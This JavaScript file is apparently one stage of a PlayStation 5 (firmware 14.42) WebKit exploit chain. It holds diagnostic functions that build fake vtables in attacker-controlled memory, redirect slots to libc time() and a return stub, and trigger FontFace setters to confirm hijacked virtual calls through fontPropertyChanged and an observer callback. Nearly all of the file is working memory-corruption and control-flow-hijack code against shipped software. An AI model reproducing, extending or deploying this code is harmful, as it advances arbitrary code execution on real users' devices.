// Probe v8 diagnostics for the K1 trigger (PS5 14.42). Loaded after
// k1-locate-v7.js and before k1-test-v8.js.
// - k1_attr_probe(face): FontFace.sizeAdjust exposure and setter parse check.
// - k1_diag_make(env): build reachTest and relayTest for the live CF+0x58 graph.
//   reachTest(kind, tag): swap the fake client vtable for a stage copy whose
//     slot4 (fontPropertyChanged) and slot6 (ref) are the empty stub and whose
//     slot7 (deref) is libc time(). time(rdi=client) writes the epoch at
//     graph+0x18; a hit proves iterateClients used the fake client.
//   relayTest(kind, wValue, tag): keep the real fake client vtable, set the
//     observer m_callback to wValue (callable exact), and call time(buf); a
//     hit at K1_JMPBUF_ORIG proves the observer relay and the callable table.
// Triggers: display ('block'/'swap'), unicodeRange ('U+0-10FFFF'/'U+1-10FFFE'),
// sizeAdjust ('110%'/'111%'); each setter calls fontPropertyChanged(face).
const K1_DISPLAY_VALUES = ['block', 'swap'];
const K1_UR_VALUES = ['U+0-10FFFF', 'U+1-10FFFE'];
let k1_display_toggle = 0;
let k1_ur_toggle = 0;

function k1_fire_attr(kind) {
  if (kind === 'sa') {
    k1_adjust_toggle ^= 1;
    k1_target_face.sizeAdjust = K1_SIZE_ADJUST[k1_adjust_toggle];
  } else if (kind === 'display') {
    k1_display_toggle ^= 1;
    k1_target_face.display = K1_DISPLAY_VALUES[k1_display_toggle];
  } else {
    k1_ur_toggle ^= 1;
    k1_target_face.unicodeRange = K1_UR_VALUES[k1_ur_toggle];
  }
}

function k1_err_text(e) {
  return String((e && e.name) || e) + ':' + String((e && e.message) || '').slice(0, 60);
}

function k1_epoch_ok(v) {
  return v > 0x50000000 && v < 0x80000000;
}

function k1_attr_probe(face) {
  const hasSA = 'sizeAdjust' in face ? 1 : 0;
  let saThrow = 'none';
  try {
    face.sizeAdjust = 'zzz';
    saThrow = 'no-throw';
  } catch (e) {
    saThrow = String((e && e.name) || e).slice(0, 40);
  }
  let saBack = '';
  try {
    saBack = String(face.sizeAdjust);
  } catch (e) {
    saBack = 'ERR';
  }
  if (saThrow === 'no-throw') {
    try {
      delete face.sizeAdjust;
    } catch (e) {}
  }
  fr_log(
    'MEASURE-K1-ATTR',
    'hasSA=' + hasSA +
      '|throw=' + saThrow +
      '|back=' + saBack +
      '|hasDisplay=' + ('display' in face ? 1 : 0) +
      '|hasUR=' + ('unicodeRange' in face ? 1 : 0),
  );
  return hasSA;
}

function k1_diag_make(env) {
  const stageView = env.stageView;
  const stageRaw = env.stageRaw;
  const backing = env.backing;
  const callable = env.callable;
  const apTable = env.apTable;
  const timeAddr = env.timeAddr;
  const cf = env.cf;
  const vt = env.vt;
  const bufAddr = backing + K1_JMPBUF_ORIG;
  // Empty vtable stub: slot4/slot6 of the picked client vtable are this stub.
  const retStub = vt - 0x31971c8;
  if (!fr_is_module_like(retStub)) throw new Error('K1_RET_STUB');
  // Fake client vtable copy in the stage: slot4/slot6 = stub, slot7 = time.
  const probeVtAddr = backing + K1_STAGE_GRAPH + 0x500;
  const fvtRaw = fr_read_memory(fr_fake_client_vt, 0x40, 'K1-PROBE-VT-RAW');
  const fSlots = [];
  for (let i = 0; i < 8; i++) fSlots.push(rd_u64(fvtRaw, i * 8));
  const writeProbeVt = (s4, s6, s7) => {
    for (let i = 0; i < 8; i++) k1_w64(stageView, K1_STAGE_GRAPH + 0x500 + i * 8, fSlots[i]);
    k1_w64(stageView, K1_STAGE_GRAPH + 0x500 + 0x20, s4);
    k1_w64(stageView, K1_STAGE_GRAPH + 0x500 + 0x30, s6);
    k1_w64(stageView, K1_STAGE_GRAPH + 0x500 + 0x38, s7);
  };
  const readBuf = (label) => {
    let v = k1_read_stage_qword(stageView, K1_JMPBUF_ORIG);
    let src = 'view';
    if (!k1_epoch_ok(v)) {
      src = 'p45';
      fr_cache.clear();
      v = rd_u64(fr_read_memory(bufAddr, 8, label), 0);
    }
    return { v, src };
  };
  const reachTest = (kind, tag) => {
    writeProbeVt(retStub, retStub, timeAddr);
    for (let i = 0; i < 0x100; i++) stageRaw[K1_JMPBUF_ORIG + i] = 0;
    k1_pack_graph(stageView, backing, cf + 0xa0, callable);
    k1_w64(stageView, K1_STAGE_GRAPH + 0x18, probeVtAddr);
    let err = 'ok';
    try {
      k1_fire_attr(kind);
    } catch (e) {
      err = k1_err_text(e);
    }
    const v = k1_read_stage_qword(stageView, K1_STAGE_GRAPH + 0x18);
    const reached = k1_epoch_ok(v) ? 1 : 0;
    fr_log(tag, 'kind=' + kind + '|v=' + hex64(v) + '|reached=' + reached + '|err=' + err + '|cycles=' + fr_stage);
    return reached;
  };
  const relayTest = (kind, wValue, tag) => {
    for (let i = 0; i < 0x100; i++) stageRaw[K1_JMPBUF_ORIG + i] = 0;
    k1_pack_graph(stageView, backing, cf + 0xa0, callable);
    k1_w64(stageView, K1_STAGE_GRAPH + 0xb0, wValue);
    k1_w64(stageView, K1_STAGE_K, apTable);
    k1_w64(stageView, K1_STAGE_K + 8, bufAddr);
    k1_w64(stageView, K1_STAGE_K + 16, timeAddr);
    let err = 'ok';
    try {
      k1_fire_attr(kind);
    } catch (e) {
      err = k1_err_text(e);
    }
    const b = readBuf('K1-RELAY-BUF');
    const ok = k1_epoch_ok(b.v) ? 1 : 0;
    fr_log(
      tag,
      'kind=' + kind +
        '|w=' + offhex(wValue - callable) +
        '|time=' + hex64(b.v) +
        '|src=' + b.src +
        '|ok=' + ok +
        '|err=' + err +
        '|cycles=' + fr_stage,
    );
    return ok;
  };
  return { reachTest, relayTest };
}
